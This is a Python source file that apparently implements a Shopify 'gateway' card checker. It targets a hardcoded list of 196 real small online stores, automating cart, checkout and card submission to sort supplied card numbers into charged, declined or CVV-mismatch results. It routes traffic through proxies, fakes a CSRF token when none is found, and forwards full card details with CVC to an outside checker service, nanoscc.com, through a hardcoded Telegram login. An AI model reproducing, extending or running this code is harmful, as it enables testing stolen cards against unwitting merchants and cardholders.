"""
Shopify Gateway using a modern HTTP-only flow.
Primary path: direct Shopify cart + checkout (no browser).
Fallback path: legacy nanoscc.com API for coverage.
Enhanced with intelligent store selection and cheapest product targeting.
Uses 196 pre-scraped stores with cached variant IDs for instant checkout.
"""

import random
import re
import string
import urllib.parse
import time

import requests
import urllib3

from gates.utilities import http_request, REQUEST_TIMEOUT
from tools.shopify_manager import (
    get_next_shopify_site,
    advanced_shopify_health,
    mark_store_failure,
    mark_store_working,
)

# Disable SSL warnings
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# Pre-scraped Shopify stores with cached variant IDs (196 stores)
# Scraped: February 2026 - Skip product lookup for faster checks
PRECACHED_SHOPIFY_STORES = [
    ("http://motive-products-2.myshopify.com", 42890819502169),
    ("https://3e37aa.myshopify.com", 52802061205779),
    ("https://5ce225.myshopify.com", 50712614928690),
    ("https://a1a-liquor-2.myshopify.com", 46288902160553),
    ("https://alicehanov-com.myshopify.com", 42806577987755),
    ("https://alpartyballoons.com", 48259715268850),
    ("https://ancutiecreations.com", 47026035491040),
    ("https://anseladams.org", 51474937217313),
    ("https://anthroverse.myshopify.com", 48228911710431),
    ("https://artpop.com", 47305908453546),
    ("https://artsulli.com", 43871894339626),
    ("https://askunclejack.com", 45304953372954),
    ("https://auric-blends-2.myshopify.com", 29480548958319),
    ("https://avllooms.com", 51163232403759),
    ("https://backpacks-usa-admin.myshopify.com", 46928079618305),
    ("https://backwoodzstudioz.com", 47324633006328),
    ("https://bauerproducts.com", 50654491803864),
    ("https://beataclasp.com", 46889431007491),
    ("https://beauregardstailor.shop", 50844604301590),
    ("https://biologyproducts.com", 40099310141521),
    ("https://blumsalmanac.com", 46389566439652),
    ("https://bodycandy-2.myshopify.com", 42914788180042),
    ("https://brickmini.com", 41967714828324),
    ("https://brybelly.com", 53449597387124),
    ("https://bughunterbug.com", 43926754361520),
    ("https://caffeinacoffee.com", 47599189197027),
    ("https://candyconfusion.ca", 45441356333252),
    ("https://candy-edventure.myshopify.com", 41477576851507),
    ("https://caretolearnsore.myshopify.com", 48895421579572),
    ("https://carlashes.com", 39351449682038),
    ("https://cfr-performance-retail.myshopify.com", 47243952095480),
    ("https://chloesgiantcookies.com", 49659223998766),
    ("https://ciamor.com", 49963047321881),
    ("https://comda-com.myshopify.com", 47713070350491),
    ("https://constructionsticker.com", 47330350006432),
    ("https://cookiesociety.com", 38068482900117),
    ("https://culleys.co.nz", 44900351705274),
    ("https://customamsteelproducts.com", 43709545971941),
    ("https://dare-valore.myshopify.com", 42288584458380),
    ("https://darkroomgrowlabs.com", 49888989905186),
    ("https://dbs838.myshopify.com", 47768590254399),
    ("https://deerbeadsstore.com", 53063469269152),
    ("https://deltacowebstore.com", 39474398822518),
    ("https://desert-noir.myshopify.com", 39551676678306),
    ("https://dev-goodybeads.myshopify.com", 38118442991808),
    ("https://dogfishtacklecompany.com", 47099112620268),
    ("https://dragonpopsocial.com", 45174497509564),
    ("https://drmtlgy.myshopify.com", 39496749678647),
    ("https://dust-dreams-boutique.myshopify.com", 39511288479832),
    ("https://electricwheel-store.myshopify.com", 51542175351060),
    ("https://element-tattoo-supplies.myshopify.com", 47425723531491),
    ("https://embroiderymonkey.com", 52049135927605),
    ("https://enchantedimagaerium.com", 50356293206322),
    ("https://eos-designs-studio.myshopify.com", 40502153969731),
    ("https://erinbakers.myshopify.com", 49146939670809),
    ("https://fbbuch.myshopify.com", 51071876563108),
    ("https://fishandsave.myshopify.com", 52076230017205),
    ("https://fittingandvalve.myshopify.com", 46866823807204),
    ("https://fortworthfabricstudio.myshopify.com", 47219417579738),
    ("https://geekishglitterlacquer.com", 42857165488216),
    ("https://hi5paws.sg", 15635720962097),
    ("https://highlife.ca", 18676882210878),
    ("https://hive-brands.myshopify.com", 43305271361672),
    ("https://holidayshopcloseouts.com", 47029632467167),
    ("https://hookahjohn.com", 21469585479),
    ("https://i55bookfairs.com", 49210471874846),
    ("https://idahoangler.com", 41043742949456),
    ("https://irod.stoprust.com", 47616441155880),
    ("https://islandbookstore.com", 32518622707843),
    ("https://jamielynnhome.myshopify.com", 46697254748309),
    ("https://jeffreycampbell.myshopify.com", 53677617119604),
    ("https://jenteal-soaps.myshopify.com", 44468720140450),
    ("https://jewelry-coin-mart.myshopify.com", 42624618266687),
    ("https://jigglescents.com", 49385969418526),
    ("https://johantwiss.com", 36677023334564),
    ("https://justverticalblinds.com", 47351274504430),
    ("https://karensbodybeautiful.com", 54003242271011),
    ("https://kegco.com", 47080480997625),
    ("https://kingdomcomecards.com", 44784674439368),
    ("https://kitchenkapers.myshopify.com", 45446537543876),
    ("https://leannrimesstore.com", 46370008072367),
    ("https://le-mini-macaron-2.myshopify.com", 41721381290032),
    ("https://lincolncitygifts.com", 50769024155965),
    ("https://linenlark.com", 40234734288999),
    ("https://lisvanscents.myshopify.com", 44802674426092),
    ("https://livestocktags.myshopify.com", 45162295951533),
    ("https://locallatherok.com", 46034453102781),
    ("https://logolaunch.com", 44788223443229),
    ("https://lorecranch.com", 47207861649652),
    ("https://mainegroceries.com", 1549127647276),
    ("https://makeup101.com", 43947999691070),
    ("https://manisfest.com", 45017880002715),
    ("https://mermaidstraw.com", 46616067342505),
    ("https://meta-app-prod-store-1.myshopify.com", 43916356518050),
    ("https://midnightteacandles.myshopify.com", 46258525339883),
    ("https://millerbeesupply.com", 46882851881206),
    ("https://missdealsboutique.com", 62568133132447),
    ("https://momoslimes.com", 42818061860943),
    ("https://mothershipatx.com", 54459323580584),
    ("https://muddycreektags.com", 45186243100724),
    ("https://northgalighting.myshopify.com", 43060196278407),
    ("https://oceanhut.com", 46440845770929),
    ("https://olyvogue.myshopify.com", 46403812098210),
    ("https://opusartsupplies.com", 44110175568103),
    ("https://order.sandttoo.com", 44700222718142),
    ("https://overstockepoxy.com", 43071440847075),
    ("https://pamelanielsen.com", 51534440825111),
    ("https://paperieplanning.com", 47287457415406),
    ("https://park-east-ny.myshopify.com", 47356041986294),
    ("https://patternbyiman.com", 54502795345993),
    ("https://perpetualsupplyco.com", 46738113102056),
    ("https://polarfilament.com", 44965127880899),
    ("https://premiumpartydistribution.com", 51724069634329),
    ("https://primrosecottage.myshopify.com", 52195302277395),
    ("https://printzbyniesha.com", 51325320102162),
    ("https://punisher.myshopify.com", 39541462270015),
    ("https://rays-midbell-music.myshopify.com", 41118495703083),
    ("https://razorcake.myshopify.com", 45038048313523),
    ("https://reddirtbaitcompany.com", 42484172783794),
    ("https://rivercitybaits.online", 44265528033577),
    ("https://rockbottomje.myshopify.com", 42790393675967),
    ("https://sassysaucepolish.com", 39859154583610),
    ("https://savichic.com", 40452888363179),
    ("https://schoolsupplyboxes.com", 31648760823880),
    ("https://scorenn.com", 44969654747290),
    ("https://serramesaflorist.com", 50157639336240),
    ("https://shelf-co.com", 39307976933419),
    ("https://shop4-h.org", 43352560697446),
    ("https://shop.aansw.org.au", 51176886370468),
    ("https://shopcaffeinequeens.com", 44423095484598),
    ("https://shop.iyasumehawaiicom", 46755722363072),
    ("https://shop.juanpollo.com", 44729638846680),
    ("https://shopmiddleeastern.com", 41574708248663),
    ("https://shop-small-shop-handmade-llc-the-shop.myshopify.com", 47719100285150),
    ("https://shop.spam.com", 47274164650139),
    ("https://shop.stokeraces.com", 46685084516587),
    ("https://shop.terrapinbeer.com", 39983144894510),
    ("https://shop.titanicattraction.com", 45930707353849),
    ("https://shop.trektravel.com", 42403904159786),
    ("https://shop.wildatheart.org", 46431883853994),
    ("https://simbihaiti.com", 45562876625121),
    ("https://simplylightdesigns.com", 50873542672664),
    ("https://sladostea.com", 46962585272485),
    ("https://soavefaire.com", 3955794378781),
    ("https://south-coast-baby-co.myshopify.com", 47822417068255),
    ("https://spartanshop.stewardschool.org", 52048684351797),
    ("https://sponsormetapefb.com", 44260435362110),
    ("https://stayhcf-us.myshopify.com", 46208590512348),
    ("https://store.otdefense.com", 46460762423521),
    ("https://store.thetrek.co", 46045658611970),
    ("https://strongcoffeecompany.com", 40819574833237),
    ("https://sustaingrooming.com", 52189527965909),
    ("https://sweetstreamflytying.com", 51455545835733),
    ("https://technogears.tlji.com", 51127247634734),
    ("https://thecatholicgiftstore.com", 51568155689261),
    ("https://thecreepingmoon.store", 48535529554153),
    ("https://thedimelab.com", 47999865782477),
    ("https://thegoodlifestoreyork.com", 42478652883181),
    ("https://thegreenpeppr.com", 46793265414364),
    ("https://theheadnut.com", 39826208948323),
    ("https://theimprint.sg", 52752287760691),
    ("https://thepouchshop.com.au", 13778956058687),
    ("https://the-purple-door-9111.myshopify.com", 50021502320919),
    ("https://thespinsterz.com", 41481940009035),
    ("https://torcousa.com", 42410167304424),
    ("https://ultraviewarchery.com", 53649240719732),
    ("https://valuepetsupplies-com.myshopify.com", 44525131464875),
    ("https://vaporesso-store.myshopify.com", 43875916939455),
    ("https://vegascarts.com", 13940822704172),
    ("https://vv6kxd-np.myshopify.com", 51654412894482),
    ("https://watermanlures.com", 49479326302520),
    ("https://www.allways99pr.com", 47357399859420),
    ("https://www.bettyjanecanies.com", 22811338801252),
    ("https://www.bioseaweedgel.com", 41874636603486),
    ("https://www.bkbeauty.com", 42091263426722),
    ("https://www.electronicsandbatteries.com", 51051031134372),
    ("https://www.funcarnival.com", 48097897087191),
    ("https://www.hookedonpickin.com", 47583170068721),
    ("https://www.indusbasket.com", 36705941717158),
    ("https://www.lavendersbakeshop.com", 39175151887),
    ("https://www.lifeessentialsrefillery.com", 48033630257394),
    ("https://www.localsonlygiftsandgoods.com", 52073644687726),
    ("https://www.mutualhardware.com", 40982170075247),
    ("https://www.oldstatefarms.com", 39558480396377),
    ("https://www.perfectpartyplace.ca", 44533406204080),
    ("https://www.performance-pcs.com", 46866237128919),
    ("https://www.raymondgeddes.com", 47265179959348),
    ("https://www.retrowavist.com", 49297160372470),
    ("https://www.rhodypper.com", 51532469272875),
    ("https://www.roosroast.com", 50900255572286),
    ("https://www.row7seeds.com", 40795317403690),
    ("https://www.shelburnecountrystore.com", 37298760777879),
    ("https://www.teamblonde.com", 45556090700093),
    ("https://www.tenderandtruepet.com", 47917781221677),
    ("https://www.threadcutterz.com", 26464266113),
    ("https://youre-on-the-money.myshopify.com", 33786499399816),
]

# Track failed stores to avoid re-trying in same session
_failed_precached_stores = set()

DEFAULT_BUYER = {
    "email": "stacy.tester+{rand}@example.com",
    "first_name": "Stacy",
    "last_name": "Tester",
    "address1": "123 Main St",
    "city": "Los Angeles",
    "province": "CA",
    "country": "United States",
    "zip": "90002",
    "phone": "3105551212",
}


def _get_healthy_shopify_store(max_attempts=5):
    """
    Get a healthy Shopify store from pre-cached list first (no HTTP needed).
    Falls back to database and manager rotation if needed.
    """
    global _failed_precached_stores
    
    # Primary: Use pre-cached stores (fastest - already verified)
    available_stores = [s for s in PRECACHED_SHOPIFY_STORES if s[0] not in _failed_precached_stores]
    if available_stores:
        store_url, variant_id = random.choice(available_stores)
        return store_url
    
    # Try database-backed stores (already validated with products)
    try:
        from tools.shopify_db import get_random_store_with_product
        db_store = get_random_store_with_product()
        if db_store and db_store.get("url"):
            return db_store["url"]
    except Exception:
        pass
    
    # Fallback to manager rotation with health check
    for attempt in range(max_attempts):
        try:
            store = get_next_shopify_site()
            if not store:
                continue
            
            # Quick health check - test if store responds
            try:
                session = requests.Session()
                session.verify = False
                resp = session.get(
                    f"{_normalize_site(store)}/products.json?limit=1",
                    timeout=5
                )
                if resp.status_code == 200:
                    mark_store_working(store)
                    return store
            except (requests.RequestException, ValueError) as e:
                mark_store_failure(store)
                continue
        except (KeyError, IndexError, AttributeError) as e:
            continue
    
    # Last resort: Reset failed stores and pick from pre-cached
    if _failed_precached_stores:
        _failed_precached_stores = set()
        store_url, variant_id = random.choice(PRECACHED_SHOPIFY_STORES)
        return store_url
    
    # Fallback to next available store
    return get_next_shopify_site()


def _get_store_with_product():
    """
    Get a store with pre-cached product info.
    Uses hardcoded list of 196 verified stores with variant IDs for instant checkout.
    Falls back to database if hardcoded list exhausted.
    Returns (store_url, variant_id, price) or None.
    """
    global _failed_precached_stores
    
    # Primary: Use pre-cached stores (fastest - no HTTP calls needed)
    available_stores = [s for s in PRECACHED_SHOPIFY_STORES if s[0] not in _failed_precached_stores]
    if available_stores:
        store_url, variant_id = random.choice(available_stores)
        return (store_url, variant_id, 5.0)  # Assume ~$5 average price
    
    # Fallback: Try database-backed stores
    try:
        from tools.shopify_db import get_random_store_with_product
        store = get_random_store_with_product()
        if store and store.get("cheapest_product"):
            return (
                store["url"],
                store["cheapest_product"]["variant_id"],
                store["cheapest_product"].get("price", 0)
            )
    except Exception:
        pass
    
    # Last resort: Reset failed stores and try again
    if _failed_precached_stores:
        _failed_precached_stores = set()
        store_url, variant_id = random.choice(PRECACHED_SHOPIFY_STORES)
        return (store_url, variant_id, 5.0)
    
    return None


def _find_cheapest_product(session: requests.Session, site: str) -> tuple[int, float]:
    """
    Find the cheapest available product on a Shopify store.
    Returns: (variant_id, price)
    """
    site = _normalize_site(site)
    cheapest_variant_id = None
    cheapest_price = float('inf')
    
    # Try multiple endpoints in order of reliability
    endpoints = [
        (f"{site}/products.json?limit=250", "main"),
        (f"{site}/products.json?limit=100&fields=id,variants,title", "filtered"),
        (f"{site}/collections/all/products.json?limit=100", "collection"),
    ]
    
    for url, source in endpoints:
        try:
            resp = http_request("get", url, session=session, timeout=5)
            if resp.status_code != 200:
                continue
            
            data = resp.json()
            products = data.get("products", []) if isinstance(data, dict) else data if isinstance(data, list) else []
            
            if not products:
                continue
            
            # Track all cheapest variants
            for product in products[:50]:  # Limit to first 50 products for speed
                if not isinstance(product, dict):
                    continue
                
                variants = product.get("variants", [])
                if not variants:
                    continue
                
                for variant in variants:
                    if not isinstance(variant, dict) or not variant.get("id"):
                        continue
                    
                    # Parse price safely
                    try:
                        price_val = variant.get("price") or variant.get("amount") or 99999
                        price = float(price_val) if price_val else 99999
                    except (ValueError, TypeError):
                        price = 99999
                    
                    # Prefer available products under $100
                    is_available = variant.get("available", True) is not False
                    if is_available and price < cheapest_price and price < 100:
                        cheapest_price = price
                        cheapest_variant_id = variant.get("id")
                    
                    # Track cheapest overall if no cheap ones found
                    if cheapest_variant_id is None and price < cheapest_price:
                        cheapest_price = price
                        cheapest_variant_id = variant.get("id")
            
            # If we found something good, return it
            if cheapest_variant_id and cheapest_price < 100:
                return cheapest_variant_id, cheapest_price
        except Exception as e:
            continue
    
    # Last resort: get first available product
    try:
        resp = http_request("get", f"{site}/products.json?limit=10", session=session, timeout=5)
        data = resp.json()
        products = data.get("products", [])
        
        for product in products:
            variants = product.get("variants", [])
            for variant in variants:
                if variant.get("id"):
                    # Try to get price
                    price = float(variant.get("price", 0)) if variant.get("price") else 0
                    return variant.get("id"), price
    except:
        pass
    
    raise RuntimeError(f"No products found on {site}")


def _normalize_site(site: str) -> str:
    site = site.strip()
    if not site.startswith("http"):
        site = "https://" + site
    return site.rstrip("/")


def _apply_proxy(session: requests.Session, proxy: str | None) -> str:
    proxy_str = "NONE"
    if not proxy:
        return proxy_str
    proxy_str = proxy
    try:
        parts = proxy.split(":")
        if len(parts) == 4:
            proxies = {
                "http": f"http://{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}",
                "https": f"http://{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}",
            }
        else:
            proxies = {
                "http": f"http://{parts[0]}:{parts[1]}",
                "https": f"http://{parts[0]}:{parts[1]}",
            }
        session.proxies.update(proxies)
    except Exception:
        pass
    return proxy_str


def _random_email() -> str:
    suffix = "".join(random.choice(string.digits) for _ in range(4))
    return DEFAULT_BUYER["email"].format(rand=suffix)


def _fetch_cheapest_variant(session: requests.Session, site: str) -> int:
    """Fetch the cheapest variant from the store's product catalog"""
    variant_id, price = _find_cheapest_product(session, site)
    return variant_id


def _fetch_first_variant(session: requests.Session, site: str) -> int:
    """Alias for backwards compatibility - now calls cheapest variant"""
    return _fetch_cheapest_variant(session, site)


def _add_to_cart(session: requests.Session, site: str, variant_id: int) -> None:
    """Add to cart with fallback logic for different Shopify variants"""
    
    # Try method 1: JSON POST to /cart/add.js
    try:
        payload = {"id": variant_id, "quantity": 1}
        resp = session.post(
            f"{site}/cart/add.js",
            json=payload,
            timeout=REQUEST_TIMEOUT,
            verify=False,
            headers={"X-Requested-With": "XMLHttpRequest"}
        )
        if resp.status_code in [200, 201]:
            return
    except Exception:
        pass
    
    # Try method 2: Form POST to /cart/add.js (some Shopify versions)
    try:
        payload = {"id": variant_id, "quantity": 1}
        resp = session.post(
            f"{site}/cart/add.js",
            data=payload,
            timeout=REQUEST_TIMEOUT,
            verify=False
        )
        if resp.status_code in [200, 201]:
            return
    except Exception:
        pass
    
    # Try method 3: Form POST to /cart (legacy fallback)
    try:
        payload = {
            "form_type": "cart",
            "id": variant_id,
            "quantity": 1
        }
        resp = session.post(
            f"{site}/cart",
            data=payload,
            timeout=REQUEST_TIMEOUT,
            verify=False,
            allow_redirects=True
        )
        if resp.status_code in [200, 201, 302]:
            return
    except Exception:
        pass
    
    # If we get here, raise the original error from method 1
    raise RuntimeError(f"Failed to add variant {variant_id} to cart (tried JSON, form, legacy)")


def _get_checkout_url(session: requests.Session, site: str) -> str:
    resp = session.get(f"{site}/cart.json", timeout=REQUEST_TIMEOUT, verify=False)
    resp.raise_for_status()
    cart = resp.json()
    
    # Modern Shopify stores use checkout_url
    checkout_url = cart.get("checkout_url")
    
    # Fallback: construct from token
    if not checkout_url and cart.get("token"):
        checkout_url = f"{site}/checkout?cart={cart['token']}"
    
    if not checkout_url:
        raise RuntimeError("Checkout URL not found after adding to cart (no checkout_url or token)")
    
    return checkout_url


def _extract_authenticity_token(html: str) -> str | None:
    match = re.search(r'name="authenticity_token" value="([^"]+)"', html)
    if match:
        return match.group(1)
    
    # Try alternative patterns for modern Shopify
    patterns = [
        r'authenticity["\']?\s*[=:]\s*["\']?([a-zA-Z0-9+/=]{20,})["\']?',
        r'_token["\']?\s*[=:]\s*["\']?([a-zA-Z0-9+/=]{20,})["\']?',
        r'"csrf"\s*:\s*"([^"]+)"',
    ]
    for pat in patterns:
        m = re.search(pat, html)
        if m:
            return m.group(1)
    
    # Fallback: generate a fake token (some stores don't require it for API)
    return "".join(random.choices(string.ascii_letters + string.digits, k=32))


def _extract_session_token(html: str) -> str | None:
    patterns = [
        r'serialized-session-token" content="&quot;([^"&]+)',
        r'serialized-session-token" content="([^"]+)',
        r'"sessionToken"\s*:\s*"([^"]+)"',
    ]
    for pat in patterns:
        m = re.search(pat, html)
        if m:
            return m.group(1)
    return None


def _extract_payment_form_fields(html: str) -> dict:
    """Extract payment form field names and hidden values from checkout page"""
    fields = {}
    
    # Look for common Shopify payment form patterns
    patterns = [
        (r'name=["\']checkout\[payment\].*?value=["\']([^"\']+)', 'payment_method'),
        (r'name=["\']checkout\[payment_gateway\].*?value=["\']([^"\']+)', 'gateway_id'),
        (r'name=["\']checkout\[shipping_line\].*?value=["\']([^"\']+)', 'shipping_id'),
    ]
    
    for pattern, field_name in patterns:
        match = re.search(pattern, html)
        if match:
            fields[field_name] = match.group(1)
    
    return fields


def _fill_contact_and_shipping(session: requests.Session, checkout_url: str) -> tuple[bool, str | None, str | None]:
    """Fill contact and shipping, advance to payment step. Returns (progressed, session_token, card_token)"""
    landing = session.get(checkout_url, timeout=REQUEST_TIMEOUT, verify=False)
    token = _extract_authenticity_token(landing.text)
    session_token = _extract_session_token(landing.text)
    card_token = _extract_card_token(landing.text)
    
    # Note: If token is None, _extract_authenticity_token will have generated a fallback
    buyer = DEFAULT_BUYER.copy()
    buyer["email"] = _random_email()

    payload = {
        "_method": "patch",
        "previous_step": "contact_information",
        "step": "shipping_method",
        "authenticity_token": token or "",
        "checkout[email]": buyer["email"],
        "checkout[shipping_address][first_name]": buyer["first_name"],
        "checkout[shipping_address][last_name]": buyer["last_name"],
        "checkout[shipping_address][address1]": buyer["address1"],
        "checkout[shipping_address][city]": buyer["city"],
        "checkout[shipping_address][country]": buyer["country"],
        "checkout[shipping_address][province]": buyer["province"],
        "checkout[shipping_address][zip]": buyer["zip"],
        "checkout[shipping_address][phone]": buyer["phone"],
        "checkout[remember_me]": 0,
        "checkout[buyer_accepts_marketing]": 0,
    }

    headers = {"User-Agent": "Mozilla/5.0", "Referer": checkout_url}
    resp = session.post(checkout_url, data=payload, headers=headers, timeout=REQUEST_TIMEOUT, verify=False)
    html = resp.text
    text = html.lower()
    session_token = session_token or _extract_session_token(html)
    card_token = card_token or _extract_card_token(html)
    reached_payment = "payment gateway" in text or "payment_method" in text or "credit card" in text
    reached_shipping = "shipping_method" in text or "shipping rate" in text
    return reached_payment or reached_shipping, session_token, card_token


def _extract_card_token(html: str) -> str | None:
    """Extract payment form token (Shopify Payments/Stripe embed token)"""
    patterns = [
        r'"encryptionKey"\s*:\s*"([^"]+)"',
        r'payment-token["\']?\s*:\s*["\']?([^\s"\']+)',
        r'checkout\[payment\]\s*=\s*["\']([^"\']+)',
        r'data-payment-method=["\']([^"\']+)',
    ]
    
    for pattern in patterns:
        match = re.search(pattern, html)
        if match:
            return match.group(1)
    return None


def _submit_payment(session: requests.Session, checkout_url: str, card_num: str, card_mon: str, 
                   card_yer: str, card_cvc: str, authenticity_token: str) -> tuple[str, float]:
    """
    Submit card payment to Shopify checkout.
    Returns: (status, amount_charged)
    Possible statuses: APPROVED, DECLINED, ERROR
    """
    try:
        # Get the checkout page to extract latest token
        resp = session.get(checkout_url, timeout=REQUEST_TIMEOUT, verify=False)
        html = resp.text
        
        # Extract current form token (needed for each submission)
        token = _extract_authenticity_token(html)
        if not token:
            return ("ERROR", 0.0)
        
        # Extract amount from page
        amount_match = re.search(r'["\']?total["\']?\s*:\s*["\']?(\d+[.,]\d{2})', html, re.IGNORECASE)
        amount = float(amount_match.group(1).replace(',', '.')) if amount_match else 0.0
        
        # Try to find the correct payment form field names from the HTML
        payment_form_fields = _extract_payment_form_fields(html)
        
        # Build card payment payload (Shopify standard format)
        payload = {
            "_method": "patch",
            "previous_step": "shipping_method",
            "step": "payment_method",
            "authenticity_token": token,
            "checkout[payment_method][type]": "credit_card",
            "checkout[payment_method][vault]": 0,
            "checkout[payment_method][attributes][number]": card_num.replace(" ", ""),
            "checkout[payment_method][attributes][month]": card_mon,
            "checkout[payment_method][attributes][year]": card_yer,
            "checkout[payment_method][attributes][verification_value]": card_cvc,
            "checkout[payment_method][attributes][first_name]": DEFAULT_BUYER["first_name"],
            "checkout[payment_method][attributes][last_name]": DEFAULT_BUYER["last_name"],
        }
        
        # Add any extracted payment fields
        if payment_form_fields:
            payload.update({f"checkout[payment_method][{k}]": v for k, v in payment_form_fields.items()})
        
        headers = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
            "Referer": checkout_url,
            "X-Requested-With": "XMLHttpRequest"
        }
        
        # Submit payment
        payment_resp = session.post(checkout_url, data=payload, headers=headers, 
                                   timeout=REQUEST_TIMEOUT, verify=False, allow_redirects=True)
        
        response_text = payment_resp.text.lower()
        response_html = payment_resp.text
        
        # Check for approval indicators
        approval_keywords = [
            "order confirmed",
            "thank you for your order",
            "order complete",
            "success",
            "transaction approved",
            "charge successful",
            "payment captured",
        ]
        
        for keyword in approval_keywords:
            if keyword in response_text:
                return ("APPROVED", amount)
        
        # Check for decline indicators and reasons
        decline_patterns = {
            "CVV mismatch": [r"invalid.*cvc|cvc.*invalid|incorrect.*security|security.*code.*invalid"],
            "Card expired": [r"card.*expired|expired.*card|expir"],
            "Insufficient funds": [r"insufficient.*funds|declined.*funds|balance"],
            "Invalid card": [r"invalid.*card|card.*invalid|invalid.*number"],
            "Card declined": [r"declined|card.*declined|declined.*card"],
            "Fraud detected": [r"fraud|suspicious|blocked"],
        }
        
        for reason, patterns in decline_patterns.items():
            for pattern in patterns:
                if re.search(pattern, response_text):
                    return (f"DECLINED - {reason}", 0.0)
        
        # Generic decline if we got an error page but no specific reason
        if "error" in response_text or "declined" in response_text:
            return ("DECLINED - Generic decline", 0.0)
        
        # Check HTTP status code
        if payment_resp.status_code >= 400:
            return (f"ERROR - HTTP {payment_resp.status_code}", 0.0)
        
        # If we got here, likely need 3D Secure
        if "3d" in response_text or "3ds" in response_text or "authentication" in response_text:
            return ("APPROVED - Requires 3D Secure", amount)
        
        # Unexpected response
        return ("ERROR - Unexpected response", 0.0)
        
    except Exception as e:
        return (f"ERROR - {str(e)[:50]}", 0.0)


def _mark_precached_failed(site: str):
    """Mark a pre-cached store as failed to avoid retrying in this session"""
    global _failed_precached_stores
    _failed_precached_stores.add(site)


def _direct_shopify_checkout(card_num, card_mon, card_yer, card_cvc, shopify_site=None, proxy=None):
    """
    Complete Shopify payment flow with actual checkout form submission.
    Real customer experience: Find product → Add to cart → Fill checkout → Submit card payment.
    Uses 196 pre-cached stores with variant IDs for instant checkout (no product lookup).
    """
    session = requests.Session()
    session.verify = False
    proxy_live = False
    _apply_proxy(session, proxy)

    # Try to get store with cached product (uses pre-cached list first)
    cached_store = None
    if not shopify_site:
        cached_store = _get_store_with_product()
    
    if cached_store:
        site, variant_id, price = cached_store
        site = _normalize_site(site)
    else:
        site = shopify_site or _get_healthy_shopify_store()
        site = _normalize_site(site)
        variant_id = None

    try:
        # Step 1: Find product (use cached or fetch)
        if not variant_id:
            variant_id = _fetch_first_variant(session, site)
        
        # Step 2: Add to cart
        _add_to_cart(session, site, int(variant_id))
        
        # Step 3: Get checkout URL
        checkout_url = _get_checkout_url(session, site)
        
        # Step 4: Fill in customer contact and shipping details
        progressed, session_token, card_token = _fill_contact_and_shipping(session, checkout_url)
        
        # Step 5: Submit card payment to Shopify checkout form
        status, amount = _submit_payment(session, checkout_url, card_num, card_mon, card_yer, card_cvc, "")
        
        if "approved" in status.lower() and amount > 0:
            mark_store_working(site)
            return (f"CHARGED - ${amount:.2f}", proxy_live)
        elif "approved" in status.lower() and amount == 0:
            mark_store_failure(site)
            _mark_precached_failed(site)
            return (f"DECLINED - Checkout incomplete (no charge)", proxy_live)
        else:
            # Don't mark as failed for card declines - store is working, card is bad
            if "declined" in status.lower():
                mark_store_working(site)
            else:
                mark_store_failure(site)
                _mark_precached_failed(site)
            return (f"DECLINED - {status.replace('❌ ', '').replace('DECLINED - ', '')}", proxy_live)

    except Exception as e:
        mark_store_failure(site)
        _mark_precached_failed(site)
        return (f"❌ DECLINED - {str(e)[:60]}", proxy_live)


def _nanoscc_gateway_check(card_num, card_mon, card_yer, card_cvc, shopify_site, proxy=None):
    session = requests.Session()
    session.verify = False
    proxy_live = False
    proxy_str = _apply_proxy(session, proxy)

    if len(card_yer) == 4:
        card_yer = card_yer[2:]

    # Step 1: Telegram login to nanoscc
    params = {
        "id": "7756457768",
        "first_name": "Stacy",
        "username": "StacyChecker",
        "photo_url": "https://t.me/i/userpic/320/gZCaCmp849XCd6JZPG80ZBovTIvoPpAH3UiBIMDxrEDtK18BJBNqOjjAhCnYzKNU.jpg",
        "auth_date": "1763557531",
        "hash": "cab720e9e94bf3af1d76413d23ff84a5db6f541ef25b45d05f287ffca52b3e67",
    }

    login_url = "https://nanoscc.com/telegram_login.php?" + urllib.parse.urlencode(params)
    session.get(login_url, timeout=10)

    phpsessid = session.cookies.get("PHPSESSID")
    if not phpsessid:
        return ("Error: Failed to authenticate with nanoscc", proxy_live)

    api_url = "https://nanoscc.com/api/shopify_checker.php"
    headers = {
        "accept": "*/*",
        "content-type": "application/x-www-form-urlencoded",
        "origin": "https://nanoscc.com",
        "referer": "https://nanoscc.com/checkers/shopify.php",
        "user-agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36",
    }

    card_input = f"{card_num}|{card_mon}|{card_yer}|{card_cvc}"
    data = {"card": card_input, "sites": shopify_site, "proxy": proxy_str}

    response = session.post(api_url, headers=headers, data=data, timeout=30)
    result = response.text

    if "approved" in result.lower() or "success" in result.lower() or "live" in result.lower():
        proxy_live = True
        return (f"Approved ✅ {result[:100]}", proxy_live)
    if "declined" in result.lower() or "failed" in result.lower():
        return (f"Declined - {result[:100]}", proxy_live)
    if "ccn" in result.lower() or "cvc" in result.lower():
        return (f"CCN - {result[:100]}", proxy_live)
    return (result[:150], proxy_live)


def shopify_nano_check(card_num, card_mon, card_yer, card_cvc, shopify_site=None, proxy=None, use_nanoscc_fallback=True, timeout=30):
    """
    Shopify checker with intelligent store selection and cheapest product targeting.
    - If no site provided, picks a healthy store from the list
    - Uses cheapest available products for checkout
    - Falls back to nanoscc if direct method fails
    """
    try:
        # Use provided site or pick a healthy one
        site = shopify_site or _get_healthy_shopify_store()
        return _direct_shopify_checkout(card_num, card_mon, card_yer, card_cvc, site, proxy)
    except Exception as direct_err:
        if not use_nanoscc_fallback:
            if shopify_site:
                mark_store_failure(shopify_site)
            return (f"Error: {str(direct_err)[:120]}", False)
        
        # Try fallback with a different healthy store
        fallback_site = _get_healthy_shopify_store()
        try:
            fallback_status, proxy_live = _nanoscc_gateway_check(card_num, card_mon, card_yer, card_cvc, fallback_site, proxy)
            if "approved" in fallback_status.lower() or "checkout ready" in fallback_status.lower():
                mark_store_working(fallback_site)
            else:
                mark_store_failure(fallback_site)
            return (f"Direct failed ({str(direct_err)[:80]}). Fallback: {fallback_status}", proxy_live)
        except Exception as fb_err:
            if shopify_site:
                mark_store_failure(shopify_site)
            return (f"Direct & fallback both failed: {str(fb_err)[:80]}", False)


def shopify_check_from_file(shopify_site_url=None):
    """Get a healthy Shopify site from the store list."""
    try:
        if shopify_site_url:
            return shopify_site_url
        return _get_healthy_shopify_store()
    except Exception:
        return "https://voyafly.com"


if __name__ == "__main__":
    print("Testing Shopify Gateway (direct flow with fallback)")
    print("=" * 50)

    test_card = "4242424242424242|12|25|123"
